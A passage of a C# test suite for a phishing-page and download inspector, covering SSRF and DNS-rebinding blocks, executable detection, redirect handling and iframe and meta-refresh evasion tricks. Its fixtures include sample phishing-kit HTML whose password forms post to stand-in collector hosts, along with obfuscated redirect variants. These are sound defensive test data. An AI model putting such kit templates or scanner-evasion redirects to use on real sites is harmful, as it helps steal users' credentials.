            : new HttpResponseMessage(HttpStatusCode.Forbidden));

        Assert.Equal(ThreatVerdict.Unknown, padded.Verdict);
        Assert.All([padded, refused], r => Assert.Contains(r.Findings, AnalysisGap.IsIn));
    }

    [Theory]
    [InlineData(null, null)]
    [InlineData("not a type", null)]
    [InlineData("text/plain", null)]
    [InlineData("image/x-foo", null)]
    [InlineData("text/plain", "attachment; filename=my file.exe")]
    public async Task Program_StaysAProgramWhateverTheSiteCallsIt(string? type, string? disposition)
    {
        var program = new byte[2000];
        "MZ"u8.CopyTo(program);
        program[60] = 0x80;
        "PE\0\0"u8.CopyTo(program.AsSpan(0x80));

        var result = await InspectAsync("https://files.example.org/a", _ =>
        {
            var response = new HttpResponseMessage { Content = new ByteArrayContent(program) };
            if (type is not null)
            {
                response.Content.Headers.TryAddWithoutValidation("Content-Type", type);
            }

            if (disposition is not null)
            {
                response.Content.Headers.TryAddWithoutValidation("Content-Disposition", disposition);
            }

            return response;
        });

        Assert.Equal(ThreatVerdict.Unknown, result.Verdict);
        Assert.Equal((disposition is null ? "a" : "my file.exe", "Windows PE Executable (MZ/PE)"), (result.Download!.FileName, result.Download.DetectedFileType));
    }

    [Fact]
    public async Task PageInUtf16AndRefreshInAHeader_AreReadLikeABrowserReadsThem()
    {
        const string kit = "<title>PayPal login</title><form action='https://harvest.example.net/p'><input type=password></form>";
        var marked = await InspectAsync("https://a.example.org/", _ => new HttpResponseMessage { Content = new ByteArrayContent([0xFF, 0xFE, .. System.Text.Encoding.Unicode.GetBytes(kit)]) { Headers = { ContentType = new("text/html") { CharSet = "utf-8" } } } });
        var sentOn = await InspectAsync("https://a.example.org/", request =>
        {
            var response = Html(request.RequestUri!.AbsolutePath == "/" ? "<p>One moment</p>" : kit);
            response.Headers.TryAddWithoutValidation("Refresh", request.RequestUri.AbsolutePath == "/" ? "0; url=/kit" : "3600; url=/later");
            return response;
        });

        Assert.All([marked, sentOn], r => Assert.Equal(ThreatVerdict.Malicious, r.Verdict));
        Assert.Equal("https://a.example.org/kit", sentOn.FinalUrl);
    }

    private static HttpResponseMessage Compressed(string encodings, string html)
    {
        var content = System.Text.Encoding.UTF8.GetBytes(html);
        foreach (var encoding in encodings.Split(", "))
        {
            using var output = new MemoryStream();
            using (Stream compressor = encoding switch
            {
                "gzip" => new GZipStream(output, CompressionLevel.Fastest),
                "br" => new BrotliStream(output, CompressionLevel.Fastest),
                "zstd" => new ZstandardStream(output, CompressionLevel.Fastest),
                _ => new ZLibStream(output, CompressionLevel.Fastest)
            })
            {
                compressor.Write(content);
            }

            content = output.ToArray();
        }

        var response = new HttpResponseMessage { Content = new ByteArrayContent(content) { Headers = { ContentType = new("text/html") } } };
        foreach (var encoding in encodings.Split(", "))
        {
            response.Content.Headers.ContentEncoding.Add(encoding);
        }

        return response;
    }

    [Theory]
    [InlineData("10.0.0.5")]
    [InlineData("169.254.169.254")]
    [InlineData("93.184.216.34", "127.0.0.1")]
    [InlineData("::ffff:192.168.1.10")]
    [InlineData]
    public async Task HostThatMovesToAnInternalAddressAfterTheCheck_IsNotConnectedTo(params string[] secondAnswer)
    {
        // The guard gets a public address, and the connection a moment later gets another one
        var guard = new SsrfGuard((_, _) => Task.FromResult(new[] { IPAddress.Parse("93.184.216.34") }));
        var inspector = new PhishingInspector(guard, (_, _) => Task.FromResult(secondAnswer.Select(IPAddress.Parse).ToArray()));

        var result = await inspector.InspectAsync("https://rebinding.example.org/");

        Assert.Equal((0, null), (result.HttpStatusCode, result.TlsSubject));
        Assert.Contains(secondAnswer.Length == 0 ? "DNS re-validation" : "DNS rebinding protection", result.BlockedReason);
        Assert.NotEqual(ThreatVerdict.Benign, result.Verdict);
    }

    private static HttpResponseMessage Html(string html) =>
        new() { Content = new StringContent(html, System.Text.Encoding.UTF8, "text/html") };

    /// <summary>A password field followed by text that never ends, or that breaks off.</summary>
    private sealed class EndlessPage(int? failAfter) : MemoryStream
    {
        private int _sent;

        public override ValueTask<int> ReadAsync(Memory<byte> buffer, CancellationToken cancellationToken = default)
        {
            if (_sent > failAfter)
            {
                throw new IOException("connection reset");
            }

            buffer.Span.Fill((byte)'x');
            "<input type=password>"u8.CopyTo(_sent == 0 ? buffer.Span : new byte[32]);
            var count = Math.Min(buffer.Length, 4096);
            _sent += count;
            return ValueTask.FromResult(count);
        }
    }

    [Fact]
    public async Task SiteThatNeverAnswers_IsNotCalledBenign()
    {
        var result = await InspectAsync("https://quiet.example.org/", _ => throw new HttpRequestException("connection refused"));

        Assert.Equal((ThreatVerdict.Unknown, 0), (result.Verdict, result.HttpStatusCode));
        Assert.Contains("connection refused", Assert.Single(result.Findings));
    }

    private static string Describe(PhishingInspectionResult result) =>
        $"{result.Verdict} {result.RiskScore} {result.OriginalUrl}: {string.Join(" | ", result.Findings)}";

    private static HttpResponseMessage Redirect(string location)
    {
        var response = new HttpResponseMessage(HttpStatusCode.Found);
        response.Headers.TryAddWithoutValidation("Location", location);
        return response;
    }

    /// <summary>Nobody knows what a page without its scripts shows, wherever a frame in it or its refresh leads.</summary>
    [Theory]
    [InlineData("<iframe src='https://www.harmless.example/' width=300 height=50></iframe>")]
    [InlineData("<iframe src='https://www.harmless.example/' style='width:100%;height:100%'></iframe>")]
    [InlineData("<meta http-equiv=refresh content='3600;url=https://www.harmless.example/'>")]
    public async Task PageThatNeedsItsScripts_IsNoAllClearBecauseOfAnother(string addition)
    {
        var result = await InspectAsync("https://start.garden-shop.example/plan", request =>
            Html(request.RequestUri!.Host == "www.harmless.example" ? "<title>Garden</title><p>We sell roses and tulips, and we are open every day from nine to five.</p>" : $"<title>Plan</title><div id=root></div>{addition}<script src=/a.js></script>"));

        Assert.Equal(ThreatVerdict.Unknown, result.Verdict);
    }

    /// <summary>A server can send its visitor on as well, and then the page does not say so.</summary>
    [Fact]
    public async Task SlowRefreshInAHeaderToAnotherSite_IsNamed()
    {
        var result = await InspectAsync("https://start.garden-shop.example/plan", _ =>
        {
            var answer = Html("<title>Plan</title><p>One moment, please. This is the plan of our garden club.</p>");
            answer.Headers.TryAddWithoutValidation("Refresh", "31; url=https://portal.garden-club.example/evil");
            return answer;
        });

        Assert.Equal(ThreatVerdict.Unknown, result.Verdict);
    }

    /// <summary>A browser shows what comes with an error, and some kits send their page like that because scanners stop there.</summary>
    [Theory]
    [InlineData(404, "<title>Sign in to your account</title><form action='https://collect.other.example/p'><input type=password name=p></form>", ThreatVerdict.Suspicious)]
    [InlineData(403, "<title>Sign in to your account</title><form action='https://collect.other.example/p'><input type=password name=p></form>", ThreatVerdict.Suspicious)]
    [InlineData(500, "<title>One moment</title><script>location.href='https://portal.garden-club.example/evil'</script>", ThreatVerdict.Suspicious)]
    [InlineData(404, "<title>Not found</title><p>There is no such page.</p>", ThreatVerdict.Unknown)]
    [InlineData(404, "<title>Not found</title><script>location.href='/'</script>", ThreatVerdict.Unknown)]
    [InlineData(503, "", ThreatVerdict.Unknown)]
    public async Task PageThatComesWithAnError_IsReadAndNeverAnAllClear(int status, string page, ThreatVerdict verdict)
    {
        var result = await InspectAsync("https://start.garden-shop.example/plan", request =>
        {
            if (request.RequestUri!.Host == "portal.garden-club.example")
            {
                return Html("<title>Sign in to your account</title><form action='https://collect.other.example/p'><input type=password name=p></form>");
            }

            var answer = Html(request.RequestUri.AbsolutePath == "/" ? "<title>Garden</title><p>We sell roses and tulips.</p>" : page);
            answer.StatusCode = request.RequestUri.AbsolutePath == "/" ? HttpStatusCode.OK : (HttpStatusCode)status;
            return answer;
        });

        Assert.Equal(verdict, result.Verdict);
        Assert.Contains(result.Findings, f => f.Contains($"HTTP {status}", StringComparison.Ordinal));
    }

    /// <summary>A visitor looks at the other site, and hacked pages often have nothing but such a frame.</summary>
    [Theory]
    [InlineData("<iframe src='https://portal.garden-club.example/evil'></iframe>", true)]
    [InlineData("<object data='https://portal.garden-club.example/evil' type='text/html'></object>", true)]
    [InlineData("<embed src='https://portal.garden-club.example/evil'>", true)]
    [InlineData("LONG<iframe src='https://portal.garden-club.example/evil' style='position:fixed;top:0;width:100%;height:100vh'></iframe>", true)]
    [InlineData("LONG<iframe src='https://portal.garden-club.example/evil' width='100%' height='100%'></iframe>", true)]
    [InlineData("<meta http-equiv=refresh content='0;https://portal.garden-club.example/evil'>", true)]
    [InlineData("<meta http-equiv=refresh content='90; url=https://portal.garden-club.example/evil'>", true)]
    // What a visitor sees at once counts for more than what comes later, and a harmless frame in front hides nothing
    [InlineData("<meta http-equiv=refresh content='3600;url=https://www.harmless.example/'><script>location.href='https://portal.garden-club.example/evil'</script>", true)]
    [InlineData("<meta http-equiv=refresh content='3600;url=https://www.harmless.example/'><iframe src='https://portal.garden-club.example/evil' style='width:100%;height:100vh'></iframe>", true)]
    [InlineData("<iframe src='https://www.harmless.example/' width=300 height=50></iframe><iframe src='https://portal.garden-club.example/evil' style='width:100%;height:100vh'></iframe>", true)]
    [InlineData("LONG<iframe src='https://portal.garden-club.example/evil' style='width:1px;min-width:100%;height:100vh'></iframe>", true)]
    [InlineData("LONG<style>iframe{width:100%;height:100vh}</style><iframe src='https://portal.garden-club.example/evil' width=1 height=1></iframe>", true)]
    [InlineData("LONG<style>.full { width: 100vw; height: 100vh }</style><iframe class='a full' src='https://portal.garden-club.example/evil'></iframe>", true)]
    [InlineData("<input type=password style='display:none'><iframe src='https://portal.garden-club.example/evil' style='width:100%;height:100%'></iframe>", true)]
    [InlineData("<meta http-equiv=refresh content='0;BLANKSurl=https://portal.garden-club.example/evil'>", true)]
    [InlineData("<meta http-equiv=refresh content='0000000000000000000000000;url=https://portal.garden-club.example/evil'>", true)]
    [InlineData("<meta http-equiv=refresh content='0;url=https:&#10;//portal.&#10;garden-club.example/evil'>", true)]
    // A map in a page, one that counts visitors, and a page that says when it ends the session
    [InlineData("LONG<iframe src='https://portal.garden-club.example/evil' width='400' height='300'></iframe>", false)]
    [InlineData("<iframe src='https://portal.garden-club.example/evil' style='display:none'></iframe>", false)]
    [InlineData("<iframe src='https://portal.garden-club.example/evil' width=1 height=1></iframe>", false)]
    [InlineData("<noscript><iframe src='https://portal.garden-club.example/evil'></iframe></noscript>", false)]
    [InlineData("LONG<meta http-equiv=refresh content='900; url=https://portal.garden-club.example/evil'>", false)]
    [InlineData("<meta http-equiv=refresh content='30'>", false)]
    [InlineData("<meta http-equiv=refresh content=' 300'>", false)]
    [InlineData("<p>Book a table here, or call us in the evening between six and ten.</p><iframe src='https://portal.garden-club.example/evil' width=600 height=500></iframe>", false)]
    [InlineData("<iframe src='/evil'></iframe>", false)]
    public async Task SiteThatAVisitorSees_IsJudged(string body, bool isSeen)
    {
        var page = $"<html><head><title>Plan</title></head><body><p>One moment, please. This is the plan of our garden club.</p>{body.Replace("BLANKS", new string(' ', 120), StringComparison.Ordinal).Replace("LONG", string.Concat(Enumerable.Repeat("<p>We meet on Tuesday and look at the roses. </p>", 20)), StringComparison.Ordinal)}</body></html>";
        var asked = new List<string>();

        var result = await InspectAsync("https://start.garden-shop.example/plan", request =>
        {
            asked.Add(request.RequestUri!.AbsoluteUri);
            return Html(request.RequestUri.Host == "portal.garden-club.example" ? "<title>Sign in to your account</title><form action='https://collect.other.example/p'><input type=password name=p></form>" : page);
        });

        Assert.Equal(isSeen, asked.Contains("https://portal.garden-club.example/evil"));
        Assert.Equal(isSeen ? ThreatVerdict.Suspicious : ThreatVerdict.Benign, result.Verdict);
    }

    private static Task<PhishingInspectionResult> InspectAsync(
        string url,
        Func<HttpRequestMessage, HttpResponseMessage>? respond = null,
        Func<string, IPAddress[]>? resolve = null)
    {
        var guard = new SsrfGuard((host, _) => Task.FromResult((resolve ?? (_ => [IPAddress.Parse("93.184.216.34")]))(host)));
        return new PhishingInspector(guard, (_, _) => new Handler(respond ?? (_ => Html("<title>Spring</title><p>Our garden opens in March.</p>"))), new StaticArtifactAnalyzer(new IocExtractor())).InspectAsync(url);
    }

    private sealed class Handler(Func<HttpRequestMessage, HttpResponseMessage> respond) : HttpMessageHandler
    {
        protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken ct) => Task.FromResult(respond(request));
    }
}
